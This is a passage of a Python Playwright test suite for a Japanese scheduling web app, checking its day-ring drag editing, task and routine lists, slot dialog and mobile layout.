        page.click("#schedule-mode-day")
        gaps = page.eval_on_selector_all("#day-ring path.gap", "els => els.map((e) => e.getAttribute('fill'))")
        self.assertTrue(gaps and all(g == "url(#ring-gap-pat)" for g in gaps), gaps)
        self.assertIn("空き", page.eval_on_selector_all("#day-ring .gap-name", "els => els.map((e) => e.textContent)"))
        # 何かを置くと、その分は空きでなくなる
        before = len(gaps)
        page.evaluate("Blocks.put({ date: '2026-11-30', start: '20:00', end: '22:00', kind: 'free', title: '自由時間' }); Schedule.refresh()")
        self.assertNotEqual(page.eval_on_selector_all("#day-ring path.gap", "els => els.map((e) => e.getAttribute('d')).join()"), "")
        self.assertGreaterEqual(len(page.query_selector_all("#day-ring path.gap")), before)

    # 予定の「1日」の画面の配置（D-264）
    DAY_TASKS = "localStorage.setItem('db.tasks', JSON.stringify([{ id: 't1', title: '申請書', plan: '2026-11-09', createdAt: 1 }]));"

    def test_day_view_fits_the_list_into_the_first_screen(self):
        """「1日｜月」と2つのボタンは見出しの行の右。凡例は置かない。iPhone 16 でも SE でも、送らずに輪の全体と一覧の1行目が見える（一言が2行のときも）"""
        for size, safe, ring in (((393, 852), (59, 34), 320), ((375, 667), (20, 0), 260)):
            page = self.clock_page(10, 0, "#schedule", size=size, safe=safe, init_script=self.DAY_TASKS)
            page.wait_for_selector("#day-ring svg", state="visible")
            page.evaluate("document.getElementById('schedule-say-line').innerHTML = '次の予定の時間だけ、<br>先に確かめておいてくれ。'")  # 端末の文字の幅によらず2行にする
            at = page.evaluate("""() => { const r = (s) => document.querySelector(s).getBoundingClientRect(), t = (s) => { const g = document.createRange(); g.selectNodeContents(document.querySelector(s)); return g.getClientRects().length; };
              return { h1: r('#view-schedule h1'), head: r('.schedule-head'), bar: r('.schedule-bar'), say: r('#schedule-say'), ring: r('#day-ring svg'), row: r('#schedule-days .schedule-row .schedule-title'), tab: r('.tabbar').top,
                lines: [t('#schedule-mode-day'), t('#schedule-mode-month')], say2: r('#schedule-say-line').height, wide: document.documentElement.scrollWidth, y: scrollY }; }""")
            self.assertEqual([at["lines"], at["wide"], at["y"], page.query_selector("#day-legend")], [[1, 1], size[0], 0, None], size)
            self.assertGreater(at["say2"], 50, size)  # 一言は2行
            self.assertGreater(at["bar"]["left"], at["h1"]["right"], size)
            self.assertLess(at["bar"]["top"], at["h1"]["bottom"], size)
            self.assertLessEqual(at["head"]["bottom"], at["say"]["top"], size)
            self.assertAlmostEqual(at["ring"]["width"], ring, delta=0.5)
            self.assertLess(at["ring"]["bottom"], at["tab"], size)
            self.assertLess(at["row"]["bottom"], at["tab"], size)
            # 見出しの高さは、ほかの画面とそろう
            page.evaluate("location.hash = '#tasks'")
            page.wait_for_selector("#view-tasks", state="visible")
            page.clock.run_for(400)
            self.assertAlmostEqual(page.eval_on_selector("#view-tasks h1", "e => e.getBoundingClientRect().top"), at["h1"]["top"], delta=0.5)

    def test_schedule_heading_row_fits_narrow_screens(self):
        """見出しの右の切り替えとボタンは、幅の狭い端末でも1行に入る。横にはみ出さず、文字は折り返さず、どれも 44px 以上で押せる"""
        for w in (320, 340, 352, 360, 375, 393):
            page = self.clock_page(10, 0, "#schedule", size=(w, 667))
            page.wait_for_selector("#day-ring svg", state="visible")
            at = page.evaluate("""() => ({ wide: document.documentElement.scrollWidth, boxes: [...document.querySelectorAll('.schedule-bar button')].map((e) => { const r = e.getBoundingClientRect(), g = document.createRange(); g.selectNodeContents(e); return [r.width, r.height, r.right, e.querySelector('svg') ? 1 : g.getClientRects().length]; }) })""")
            self.assertEqual([at["wide"], len(at["boxes"])], [w, 4])
            for bw, bh, right, lines in at["boxes"]:
                self.assertGreaterEqual(bw, 43.9, w)
                self.assertGreaterEqual(bh, 43.9, w)
                self.assertLessEqual(right, w - 15.9, w)
                self.assertEqual(lines, 1, w)

    def test_small_ring_keeps_text_and_handles_readable(self):
        """背の低い端末の輪（260px）でも、札・時刻の数字・「空き」・選んだ予定の名前の文字と、つまみの大きさ（押せる範囲 44px）は、320px の輪と同じに見える"""
        seen = {}
        for size in ((393, 852), (375, 667)):
            page = self.clock_page(10, 0, "#schedule", size=size, day=30)
            page.wait_for_selector("#day-ring svg", state="visible")
            page.evaluate("document.getElementById('day-ring').scrollIntoView({ block: 'center' })")
            hold, _ = self.guide_ring(page)
            texts = lambda: page.evaluate("""() => { const svg = document.querySelector('#day-ring svg'), k = svg.getBoundingClientRect().width / 320, px = (s, a) => [...svg.querySelectorAll(s)].map((e) => Math.round(parseFloat(e.getAttribute(a)) * k * 10) / 10);
              return [px('.ring-hour', 'font-size')[0], px('.gap-name', 'font-size')[0], px('.ring-name:not(.gap-name)', 'font-size')[0], px('.ring-chip', 'height')[0], px('.ring-chip', 'rx')[0]]; }""")
            names = page.eval_on_selector_all("#day-ring .ring-name", "els => els.map((e) => e.textContent)")
            base = texts()
            hold(12 * 60 + 15)
            handle = page.evaluate("""() => { const svg = document.querySelector('#day-ring svg'), k = svg.getBoundingClientRect().width / 320, scale = (e) => { const m = e.getCTM(); return Math.hypot(m.a, m.b); };
              const hit = svg.querySelector('.ring-handle-hit'), dot = svg.querySelector('.ring-handle-dot'), sub = svg.querySelector('.ring-sub');
              return [Math.round(hit.getBBox().width * scale(hit)), Math.round(dot.getBBox().width * scale(dot)), Math.round(sub.getAttribute('font-size') * k), sub.textContent]; }""")
            seen[size] = [names, base, handle]
            # 30分の短い弧でも、真ん中を持てば時間帯ごと動く（つまみの押せる範囲に隠れない）
            _, drag = self.guide_ring(page)
            drag(12 * 60 + 15, 13 * 60 + 15)
            self.assertEqual(page.text_content("#day-ring .ring-center"), "13:00〜13:30", size)
        self.assertEqual(seen[(393, 852)][1:], [[11, 10, 11.5, 17, 4.5], [44, 28, 12, "昼食（30分）"]])
        self.assertEqual(seen[(375, 667)], seen[(393, 852)])

    def test_day_list_has_headings(self):
        """一覧の小見出し（D-264）：タスクの上に「今日のタスク」、それ以外の上に「予定」。見出しとして読み上げる。並び順は変えない（D-223）。タスクがない日は「予定」だけ"""
        page = self.clock_page(10, 0, "#schedule", init_script=self.DAY_TASKS + "localStorage.setItem('db.events', JSON.stringify([{ id: 'e1', title: '休館日', allDay: true, date: '2026-11-09', repeat: [] }]));")
        page.wait_for_selector("#day-ring svg", state="visible")
        shown = lambda: page.eval_on_selector_all("#schedule-days :is(h3, li)", "els => els.map((e) => e.tagName === 'H3' ? '#' + e.textContent : e.classList.contains('task-due') ? 'タスク' : e.classList.contains('routine-summary') ? '毎日' : e.querySelector('.schedule-title').textContent)")
        self.assertEqual(shown(), ["#今日のタスク", "タスク", "#予定", "休館日", "毎日"])
        self.assertEqual(page.eval_on_selector_all("#schedule-days ul", "els => els.map((e) => document.getElementById(e.getAttribute('aria-labelledby')).textContent)"), ["今日のタスク", "予定"])
        page.click("#day-next")
        self.assertEqual(shown(), ["#予定", "毎日"])
        page.evaluate("Tasks.addFor('明日の分', '2026-11-10', 30); Schedule.refresh()")
        self.assertEqual(shown(), ["#タスク", "タスク", "#予定", "毎日"])  # 今日ではない日は「今日の」を付けない
        page.click("#schedule-mode-month")
        self.assertEqual(page.locator("#cal-day-list h3").count(), 0)

    def test_ring_drag_resize_move_overlap_and_save(self):
        """輪の上で動かす（D-124・D-127・D-129）：長押しで選ぶと両端につまみ。つまみで伸び縮み、弧を持って時間帯ごと移す（5分きざみ）。
        選んでいる間は輪の中央に時刻と名前。離すとすぐこの端末に保存する（予定は db.events。D-165）。ほかの予定と重なると弧に印。下の欄は出さない"""
        page = self.clock_page(9, 0, "#schedule", day=30, size=(393, 852))
        page.evaluate(self.SUMMARY_EVENTS, [[30, 10, 0, 11, 0, "定例会議"], [30, 14, 0, 15, 0, "面談"]])
        meeting = lambda: [[e["date"], e["start"], e["end"]] for e in json.loads(page.evaluate("localStorage.getItem('db.events')")) if e["title"] == "定例会議"]
        page.click("#schedule-mode-day")
        page.evaluate("window.scrollTo(0, document.getElementById('day-ring').getBoundingClientRect().top + scrollY - 40)")
        def at(h, m, rr=114):
            return page.evaluate("""([h, m, rr]) => { const r = document.querySelector('#day-ring svg').getBoundingClientRect();
              const a = ((h * 60 + m) / 1440) * 2 * Math.PI - Math.PI / 2, k = rr / 320 * r.width;
              return [r.left + r.width / 2 + k * Math.cos(a), r.top + r.height / 2 + k * Math.sin(a)]; }""", [h, m, rr])
        def hold(h, m):  # 長押し
            page.mouse.move(*at(h, m))
            page.mouse.down()
            page.clock.run_for(500)
            page.mouse.up()
        center = lambda: [page.text_content("#day-ring .ring-center"), page.text_content("#day-ring .ring-sub")]
        self.assertEqual(page.query_selector("#day-edit"), None)  # 選んだときの欄はない（D-129）
        hold(10, 30)
        self.assertEqual(center(), ["10:00〜11:00", "定例会議（1時間）"])
        self.assertTrue(page.is_hidden("#event-form"))  # 長押しは画面を開かない
        self.assertEqual(page.eval_on_selector_all("#day-ring .ring-handle", "els => els.length"), 2)
        r = page.eval_on_selector("#day-ring .ring-handle-hit", "e => { const b = e.getBoundingClientRect(); return b.width; }")
        self.assertGreaterEqual(r, 44)  # 指で押せる大きさ
        # つまみ W2（D-133）：六角形の札と溝。弧の両端に白い線。選んだ予定の札と、つまみの近くの札は出さない
        self.assertEqual(page.eval_on_selector_all("#day-ring .ring-handle polygon.ring-handle-dot", "els => els.length"), 2)
        self.assertEqual(page.eval_on_selector_all("#day-ring line.ring-edge", "els => els.length"), 2)
        self.assertNotIn("定例会議", page.eval_on_selector_all("#day-ring .ring-name", "els => els.map((e) => e.textContent)"))
        near = page.evaluate("""() => { const hs = [...document.querySelectorAll('#day-ring .ring-handle-hit')].map((c) => c.getBoundingClientRect());
          const svg = document.querySelector('#day-ring svg').getBoundingClientRect(), k = 320 / svg.width;
          return [...document.querySelectorAll('#day-ring rect.ring-chip')].some((r) => { const b = r.getBoundingClientRect();
            return hs.some((h) => Math.hypot((b.x + b.width / 2) - (h.x + h.width / 2), (b.y + b.height / 2) - (h.y + h.height / 2)) * k < 26); }); }""")
        self.assertFalse(near)
        # 終わりのつまみを 11:00 → 12:00 へ
        page.mouse.move(*at(11, 0))
        page.mouse.down()
        page.mouse.move(*at(11, 30), steps=3)
        page.mouse.move(*at(12, 0), steps=3)
        self.assertEqual(page.text_content("#day-ring .ring-center"), "10:00〜12:00")  # 動かしている間の時刻
        page.mouse.up()
        self.assertEqual(meeting(), [["2026-11-30", "10:00", "12:00"]])  # 離すとすぐ保存
        page.wait_for_function("document.querySelector('#day-ring .ring-sub').textContent === '定例会議（2時間）'", timeout=3_000)  # 選んだまま、続けて動かせる
        # 弧を持って 13:30 から始まるように動かす → 面談と重なる（弧に印。文の知らせは出さない）
        page.mouse.move(*at(11, 0))
        page.mouse.down()
        page.mouse.move(*at(12, 0), steps=3)
        page.mouse.move(*at(14, 30), steps=3)
        page.mouse.up()
        page.wait_for_function("document.querySelector('#day-ring .ring-center').textContent === '13:30〜15:30'", timeout=3_000)
        self.assertIn("overlap", page.get_attribute("#day-ring .ring-seg.selected", "class"))
        self.assertEqual(meeting(), [["2026-11-30", "13:30", "15:30"]])
        self.assertIn("「定例会議」を 10:00〜12:00 → 13:30〜15:30 にしました", page.text_content("#routine-msg"))  # 前の時刻も出す（D-133）
        # 空いている所を押すと選ぶのをやめるだけ。もう一度押すと、今度は予定の画面が開く
        page.mouse.click(*at(20, 30))  # 夕食（20:00 まで）の外
        self.assertEqual(page.query_selector_all("#day-ring .ring-handle"), [])
        self.assertTrue(page.is_hidden("#slot"))
        page.mouse.click(*at(14, 0))
        self.assertTrue(page.is_visible("#event-form"))
        page.click("#event-cancel")
        # 輪に置いた時間：始まりのつまみで縮めると、離したときにこの端末に保存
        page.evaluate("Blocks.put({ id: 'x', date: '2026-11-30', start: '19:00', end: '20:00', kind: 'free', title: '自由時間' }); Schedule.refresh()")
        hold(19, 30)
        page.mouse.move(*at(19, 0))
        page.mouse.down()
        page.mouse.move(*at(19, 20), steps=3)
        page.mouse.up()
        self.assertEqual(center(), ["19:20〜20:00", "自由時間（40分）"])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.blocks')"))[0]["start"], "19:20")
        page.mouse.move(*at(19, 10))  # 続けて同じものを動かせる（始まりのつまみを 40分前へ）
        page.mouse.down()
        page.mouse.move(*at(18, 30), steps=3)
        page.mouse.up()
        b = json.loads(page.evaluate("localStorage.getItem('db.blocks')"))[0]
        self.assertEqual([b["start"], b["end"]], ["18:40", "20:00"])

    def test_ring_moves_routine_for_that_day_only(self):
        """毎日の時刻も輪の上で動かす（D-126・D-129）：その日だけの変更に書く（平日・休日の時刻は変えない）。食事・入浴は動かすのと長さ、
        仕事は両端と全体、睡眠は0時・24時で切れていない端だけ。平日の時刻と同じに戻すと、その日だけの変更は消える"""
        page = self.clock_page(9, 0, "#schedule", day=30, size=(393, 852))  # 2026-11-30（月）
        page.click("#schedule-mode-day")
        page.evaluate("window.scrollTo(0, document.getElementById('day-ring').getBoundingClientRect().top + scrollY - 40)")
        def at(h, m, rr=114):
            return page.evaluate("""([h, m, rr]) => { const r = document.querySelector('#day-ring svg').getBoundingClientRect();
              const a = ((h * 60 + m) / 1440) * 2 * Math.PI - Math.PI / 2, k = rr / 320 * r.width;
              return [r.left + r.width / 2 + k * Math.cos(a), r.top + r.height / 2 + k * Math.sin(a)]; }""", [h, m, rr])
        def hold(h, m):
            page.mouse.move(*at(h, m))
            page.mouse.down()
            page.clock.run_for(500)
            page.mouse.up()
        def drag(a, b):
            page.mouse.move(*at(*a))
            page.mouse.down()
            page.mouse.move(*at(*b), steps=4)
            page.mouse.up()
        center = lambda: [page.text_content("#day-ring .ring-center"), page.text_content("#day-ring .ring-sub")]
        handles = lambda: page.eval_on_selector_all("#day-ring .ring-handle", "els => els.map((e) => e.dataset.drag)")
        overrides = lambda: json.loads(page.evaluate("localStorage.getItem('db.routineOverrides') || '{}'"))
        base = page.evaluate("Routine.load().weekday")
        # 昼食：両端につまみ（短いので弧の外へずらす）。弧を持って 12:30 へ
        hold(12, 15)
        self.assertEqual(center(), ["12:00〜12:30", "昼食（30分）"])
        self.assertEqual(handles(), ["start", "end"])
        drag((12, 15), (12, 45))
        self.assertEqual(center(), ["12:30〜13:00", "昼食（30分）"])
        self.assertEqual(overrides(), {"2026-11-30": {"lunch": "12:30"}})
        self.assertEqual("11/30(月)の昼食を 12:00〜12:30 → 12:30〜13:00 にしました", page.text_content("#routine-msg"))  # 「（この日だけ）」は付けない（D-131）
        self.assertEqual(page.evaluate("Routine.load().weekday"), base)  # 平日の時刻は変えない
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-11-30')).lunch"), "12:30")  # 声掛け・ホームの記録ボタンはこの時刻を使う
        self.assertEqual(page.evaluate("Routine.timesFor(parseDay('2026-12-01')).lunch"), "12:00")
        # 昼食の長さ：終わりのつまみ（13:00 から30分外の 13:30）を 14:00 へ → 1時間。長さもその日だけ
        drag((13, 30), (14, 0))
        self.assertEqual(center(), ["12:30〜13:30", "昼食（1時間）"])
        self.assertEqual(overrides(), {"2026-11-30": {"lunch": "12:30", "lunch_min": 60}})
        self.assertEqual(page.evaluate("Routine.lengthFor(parseDay('2026-12-01'), 'lunch')"), 30)  # ほかの日は設定の長さのまま（D-155）
        # 輪の外（日付の見出し）を押すと、選ぶのをやめる。動かした時刻は保存したまま（D-131）
        page.click("#day-title")
        self.assertEqual(handles(), [])
        self.assertEqual(center()[1], "")
        self.assertEqual(overrides(), {"2026-11-30": {"lunch": "12:30", "lunch_min": 60}})
        # 輪の真ん中を押しても、選ぶのをやめるだけ（画面は開かない）
        hold(12, 45)
        self.assertEqual(handles(), ["start", "end"])
        page.mouse.click(*at(0, 0, 0))
        self.assertEqual(handles(), [])
        self.assertTrue(page.is_hidden("#routine-day"))
        # 仕事：終わりのつまみで 18:30 → 19:00
        hold(16, 0)
        self.assertEqual(handles(), ["start", "end"])
        drag((18, 30), (19, 0))
        self.assertEqual(center()[0], "09:00〜19:00")
        self.assertEqual(overrides()["2026-11-30"], {"lunch": "12:30", "lunch_min": 60, "work_end": "19:00"})
        # 夜の睡眠（23:30〜24:00 で切れている）：始まりのつまみだけ（短いので 30分外の 23:00 に出る）。15分前へ動かして就寝を 23:15 に
        hold(23, 45)
        self.assertEqual(center()[1], "睡眠（30分）")
        self.assertEqual(handles(), ["start"])
        drag((23, 0), (22, 45))
        self.assertEqual(overrides()["2026-11-30"]["sleep"], "23:15")
        # 朝の睡眠（0時で切れている）：終わり＝この日の起床を 06:30 に
        hold(3, 0)
        self.assertEqual(handles(), ["end"])
        drag((7, 0), (6, 30))
        self.assertEqual(overrides()["2026-11-30"]["wake"], "06:30")
        # 昼食を平日の時刻（12:00）・30分に戻すと、その日だけの変更は消える
        hold(13, 0)
        drag((13, 0), (12, 30))
        drag((13, 30), (13, 0))
        self.assertNotIn("lunch", overrides()["2026-11-30"])
        self.assertNotIn("lunch_min", overrides()["2026-11-30"])

    def test_day_list_shows_each_task_once_together(self):
        """「1日」の一覧（D-223）：時間を置いたタスクも1回だけ。毎日の時刻の行をはさまず続けて並べ、同じ形（左に札・右に四角）で名前の下に時刻"""
        task = lambda i, t, **k: {"id": i, "title": t, "due": None, "plan": "2026-11-30", "done": False, "createdAt": 1, **k}
        block = lambda i, s, e, t, tid, kind="task": {"id": i, "date": "2026-11-30", "start": s, "end": e, "kind": kind, "title": t, "taskId": tid, "color": None, "createdAt": 1, "updatedAt": 1}
        data = {"db.tasks": [task("a", "絵"), task("b", "資料"), task("c", "読書", plan="2026-12-05")],
                "db.blocks": [block("1", "21:00", "22:00", "絵", "a"), block("2", "10:00", "10:30", "読書", "c"), block("3", "19:00", "19:30", "消したタスク", "gone"), block("4", "22:00", "22:30", "自由時間", None, "free")],
                "db.events": [{"id": "e", "title": "電話", "allDay": False, "date": "2026-11-30", "start": "20:00", "end": "20:30"}]}
        init = "".join("localStorage.getItem('%s') || localStorage.setItem('%s', %s);" % (k, k, json.dumps(json.dumps(v))) for k, v in data.items())
        page = self.clock_page(9, 41, "#schedule", day=30, init_script=init)
        page.click("#schedule-mode-day")
        rows = lambda: page.eval_on_selector_all("#schedule-days .schedule-row", """els => els.map((e) => [e.querySelector('.schedule-time').textContent, e.querySelector('.schedule-title, .routine-summary-main').firstChild.textContent,
          (e.querySelector('.task-when') || { textContent: '' }).textContent, Boolean(e.querySelector('.task-done-btn'))])""")
        want = [["タスク", "資料", "", True], ["タスク", "読書", "10:00〜10:30", True], ["タスク", "消したタスク", "19:00〜19:30", False], ["タスク", "絵", "21:00〜22:00", True]]
        self.assertEqual(rows()[:4], want)
        self.assertEqual([[r[0], r[1]] for r in rows()[4:]], [["毎日", rows()[4][1]], ["20:00", "電話"], ["22:00", "自由時間"]])
        # 札・名前・四角の位置が、時間を決めていないタスクの行と同じ
        at = page.eval_on_selector_all("#schedule-days .task-due", "els => els.map((e) => ['.task-tag', '.schedule-title', '.task-done-btn'].map((s) => e.querySelector(s)).map((x) => x && Math.round(x.getBoundingClientRect().left)))")
        self.assertEqual([at[1], at[3], at[2][:2]], [at[0], at[0], at[0][:2]])
        left = page.eval_on_selector_all("#schedule-days .event-row .schedule-time, #schedule-days .block-row .schedule-time", "els => els.map((e) => Math.round(e.getBoundingClientRect().left))")
        self.assertEqual(left, [at[0][0]] * 2)
        # 四角で完了：線を引いて同じ場所に残る。時刻には線をかけない。行を押すと時間を直す
        page.click("#schedule-days .task-due:has-text('絵') .task-done-btn")
        page.wait_for_selector("#schedule-days .task-due.done:has-text('絵') .task-done-btn[aria-pressed=true]", timeout=3_000)
        page.clock.run_for(1000)
        self.assertEqual(rows()[:4], want)
        self.assertTrue(page.evaluate("JSON.parse(localStorage.getItem('db.tasks')).find((t) => t.id === 'a').done"))
        self.assertTrue(page.is_hidden("#slot"))
        page.click("#schedule-days .block-btn:has-text('読書')")
        self.assertEqual([page.text_content("#slot-heading"), page.input_value("#slot-start")], ["11/30(月)のタスクを編集", "10:00"])
        self.assertEqual(page.text_content("#slot-tasks [aria-pressed=true] .slot-task-name"), "読書")

    def test_slot_task_list_one_per_line(self):
        """輪に入れる画面の「やるタスク」（D-223）：1行に1つ。その日のタスクが先、あとは期限の近い順。7件からは5件＋「ほか◯件」。新しいタスクの欄は押してから"""
        task = lambda i, t, due=None, plan=None: {"id": i, "title": t, "due": due, "plan": plan, "done": False, "createdAt": int(i)}
        tasks = [task("1", "期限なし"), task("2", "先の期限", "2026-12-20"), task("3", "近い期限", "2026-12-02"), task("4", "今日やる", None, "2026-11-30"), task("5", "今日まで", "2026-11-30"), task("6", "六"), task("7", "七")]
        page = self.clock_page(9, 41, "#schedule", day=30, init_script="localStorage.getItem('db.tasks') || localStorage.setItem('db.tasks', %s)" % json.dumps(json.dumps(tasks)))
        page.click("#schedule-mode-day")
        tap = """() => { const svg = document.querySelector('#day-ring svg'); const r = svg.getBoundingClientRect(); const a = (14 / 24) * 2 * Math.PI - Math.PI / 2, rr = 114 / 320 * r.width;
          svg.dispatchEvent(new MouseEvent('click', { clientX: r.left + r.width / 2 + rr * Math.cos(a), clientY: r.top + r.height / 2 + rr * Math.sin(a), bubbles: true })); }"""
        page.evaluate(tap)
        page.click("#slot .slot-kinds [data-kind=task]")
        rows = lambda: page.eval_on_selector_all("#slot-tasks button", "els => els.map((e) => [...e.childNodes].map((n) => n.textContent))")
        first = [["今日まで", "今日"], ["今日やる", "今日"], ["近い期限", "12/2(水)まで"], ["先の期限", "12/20(日)まで"], ["期限なし", ""]]
        self.assertEqual(rows(), first + [["ほか2件 ▾"]])
        box = page.eval_on_selector_all("#slot-tasks .slot-task-name", "els => els.map((e) => Math.round(e.getBoundingClientRect().left))")
        self.assertEqual(len(set(box)), 1)
        self.assertGreaterEqual(min(page.eval_on_selector_all("#slot-tasks button, #slot-task-add", "els => els.map((e) => e.getBoundingClientRect().height)")), 44)
        self.assertEqual(page.evaluate("(() => { const d = document.getElementById('slot'); return d.scrollHeight - d.clientHeight; })()"), 0)  # iPhone 15 ではスクロールせずに「入れる」まで見える
        page.click("#slot-tasks .slot-task-more")
        self.assertEqual(rows(), first + [["六", ""], ["七", ""]])
        # 選ぶ → 新しいタスクの欄を開くと選びが外れ、選び直すと欄が閉じる
        page.click("#slot-tasks button:has-text('七')")
        self.assertEqual(page.text_content("#slot-tasks [aria-pressed=true] .slot-task-name"), "七")
        self.assertTrue(page.is_hidden("#slot-task-new"))
        page.click("#slot-task-add")
        self.assertEqual([page.evaluate("document.activeElement.id"), page.locator("#slot-tasks [aria-pressed=true]").count(), page.is_hidden("#slot-task-add")], ["slot-task-new", 0, True])
        page.click("#slot-save")
        self.assertIn("新しく作って", page.text_content("#slot-status"))
        page.fill("#slot-task-new", "途中")
        page.click("#slot-tasks button:has-text('期限なし')")
        self.assertEqual([page.input_value("#slot-task-new"), page.is_hidden("#slot-task-new"), page.is_visible("#slot-task-add")], ["", True, True])
        # 開き直すと、また5件から
        page.click("#slot-cancel")
        page.evaluate(tap)
        page.click("#slot .slot-kinds [data-kind=task]")
        self.assertEqual(len(rows()), 6)

    def test_ring_slot_task_free_other_and_colors(self):
        """輪の空きに入れる（D-112）：タスク（選ぶ・新しく作る。やる日をその日に、見込み時間が空なら長さにそろえる）・自由時間・そのほか（名前と色）。
        この端末に置き、輪と一覧に出る。押すと直す・消す。色は設定で項目ごとに変えられる（D-111）"""
        tasks = [{"id": "a", "title": "資料", "due": "2026-12-02", "done": False, "createdAt": 1}]
        page = self.clock_page(9, 41, "#schedule", day=30, init_script="localStorage.setItem('db.tasks', %s)" % json.dumps(json.dumps(tasks)))
        page.click("#schedule-mode-day")
        tap = lambda hh, mm: page.evaluate("""([h, m]) => { const svg = document.querySelector('#day-ring svg'); const r = svg.getBoundingClientRect();
          const a = ((h * 60 + m) / 1440) * 2 * Math.PI - Math.PI / 2, rr = 114 / 320 * r.width;
          svg.dispatchEvent(new MouseEvent('click', { clientX: r.left + r.width / 2 + rr * Math.cos(a), clientY: r.top + r.height / 2 + rr * Math.sin(a), bubbles: true })); }""", [hh, mm])
        tap(14, 10)  # 仕事の時間の中：押すとすぐ入れる画面（D-129）
        self.assertTrue(page.is_visible("#slot .slot-kinds [data-kind=event]"))  # 予定はいつでも足せる（D-164。前はカレンダーをつなぐまで出さなかった）
        page.click("#slot-save")
        self.assertEqual(page.text_content("#slot-status"), "種類を選んでください")
        page.click("#slot .slot-kinds [data-kind=task]")
        page.click("#slot-tasks button:has-text('資料')")
        page.fill("#slot-end", "15:30")
        page.click("#slot-save")
        self.assertTrue(page.is_hidden("#slot"))
        blocks = json.loads(page.evaluate("localStorage.getItem('db.blocks')"))
        self.assertEqual([(b["date"], b["start"], b["end"], b["kind"], b["title"], b["taskId"]) for b in blocks], [("2026-11-30", "14:00", "15:30", "task", "資料", "a")])
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertEqual([t["plan"], t["estimate"]], ["2026-11-30", 90])
        self.assertIn("タスク 14:00〜15:30", page.get_attribute("#day-ring svg", "aria-label").replace("資料", "タスク"))
        # 新しいタスクを作って置く
        tap(20, 40)
        page.click("#slot .slot-kinds [data-kind=task]")
        page.click("#slot-task-add")
        page.fill("#slot-task-new", "読書")
        page.click("#slot-save")
        new = [x for x in json.loads(page.evaluate("localStorage.getItem('db.tasks')")) if x["title"] == "読書"][0]
        self.assertEqual([new["plan"], new["estimate"], new["due"]], ["2026-11-30", 60, None])
        # 自由時間・そのほか
        tap(16, 10)
        page.click("#slot .slot-kinds [data-kind=free]")
        page.click("#slot-save")
        tap(17, 10)
        page.click("#slot .slot-kinds [data-kind=other]")
        page.click("#slot-save")
        self.assertIn("名前", page.text_content("#slot-status"))
        page.fill("#slot-name", "散歩")
        page.click("#slot-colors [aria-label=空色]")
        page.fill("#slot-end", "17:45")
        page.click("#slot-save")
        blocks = {b["title"]: b for b in json.loads(page.evaluate("localStorage.getItem('db.blocks')"))}
        self.assertEqual((blocks["自由時間"]["kind"], blocks["自由時間"]["start"], blocks["自由時間"]["end"]), ("free", "16:00", "17:00"))
        self.assertEqual((blocks["散歩"]["kind"], blocks["散歩"]["color"], blocks["散歩"]["end"]), ("other", "c8", "17:45"))
        self.assertIn("ring-seg other c8", page.eval_on_selector_all("#day-ring path", "els => els.map((e) => e.getAttribute('class')).join('|')"))
        rows = [r[:2] for r in self.schedule_rows(page, "2026-11-30") if r[0] in ("タスク", "16:00", "17:00")]
        self.assertEqual(rows, [["タスク", "資料14:00〜15:30"], ["タスク", "読書20:30〜21:30"], ["16:00", "自由時間"], ["17:00", "散歩そのほか"]])
        # 押して直す・消す
        page.click("#schedule-days .block-btn:has-text('自由時間')")
        self.assertEqual(page.text_content("#slot-heading"), "11/30(月)の自由時間を編集")
        page.click("#slot-delete")
        self.assertNotIn("自由時間", [b["title"] for b in json.loads(page.evaluate("localStorage.getItem('db.blocks')"))])
        # 色（D-111・D-239）：はじめは毎日のルーティンが寒色、自分で入れたものが金の系統。設定で変える
        colors = lambda: page.evaluate("() => ['sleep', 'work', 'meal', 'bath', 'task'].map((k) => [...document.querySelector('#day-ring .ring-seg.' + k).classList].pop())")
        self.assertEqual(colors(), ["c1", "c2", "c3", "c8", "c6"])
        page.evaluate("location.hash = '#set-plan'")
        page.click("#ring-colors [data-ring=sleep]")
        page.click("#ring-color-pick [aria-label=空色]")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["ringColors"], {"sleep": "c8"})
        page.evaluate("location.hash = '#schedule'")
        self.assertEqual(colors(), ["c8", "c2", "c3", "c8", "c6"])
        page.evaluate("location.hash = '#set-plan'")
        page.click("#ring-colors [data-ring=sleep]")
        page.click("#ring-color-reset")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.prefs')"))["ringColors"], {})

    def test_routine_view_always_compact(self):
        """予定の一覧の毎日の時刻は、いつも1行にまとめる（D-101・D-169。選ぶ所はなくした。前に「すべて」「出さない」を選んでいても同じ）。
        右に「開く ▾」、開くと「閉じる ▴」。開いた行は右に「›」で、押すとその日だけ変えられる"""
        init = "localStorage.setItem('db.prefs', JSON.stringify({ voice: false, routineView: 'hidden' }))"
        page = self.clock_page(10, 0, "#schedule", init_script=init)
        page.wait_for_selector("#view-schedule", state="visible")
        self.assertEqual(page.query_selector_all("#routine-view, [data-rview]"), [])
        self.show_day(page, "2026-11-09")
        day = "#schedule-days .schedule-day[data-date='2026-11-09']"
        texts = page.eval_on_selector_all(day + " .schedule-row", "els => els.map((e) => e.textContent)")
        self.assertEqual(texts[0], "毎日起床・食事など 8件07:00〜23:30 ・ 次 昼食 12:00開く ▾")
        self.assertFalse(any("起床" in t for t in texts[1:]))  # まとめの行の名前（起床・食事など。D-274）のほかに、起床の行はない
        self.assertEqual(page.query_selector_all(day + " .routine-row-item"), [])
        btn = day + " .routine-summary-btn"
        page.click(btn)
        self.assertEqual([page.get_attribute(btn, "aria-expanded"), page.text_content(btn + " .routine-summary-mark")], ["true", "閉じる ▴"])
        wake = day + " .routine-row-item:has-text('起床')"
        self.assertEqual([page.text_content(wake + " .row-go"), page.query_selector(wake + " svg")], ["›", None])  # 鉛筆はやめた
        page.click(btn)
        self.assertEqual(page.query_selector(wake), None)
        # ほかの予定がなく毎日の時刻もない日は「予定なし」
        page.evaluate("""() => { const orig = SampleData.eventsOn;
          SampleData.eventsOn = (d) => d.getDate() === 11 ? [] : orig(d); Schedule.refresh(); }""")
        self.show_day(page, "2026-11-11")
        self.assertEqual(page.text_content("#schedule-days .schedule-day[data-date='2026-11-11'] .schedule-row"), "予定なし")

    def test_schedule_line_ignores_all_day_events(self):
        """終日の予定は「今日の分はまだ残っている」に数えない（D-093）"""
        page = self.schedule_page(hour=10)
        line = lambda: page.text_content("#schedule-say-line")
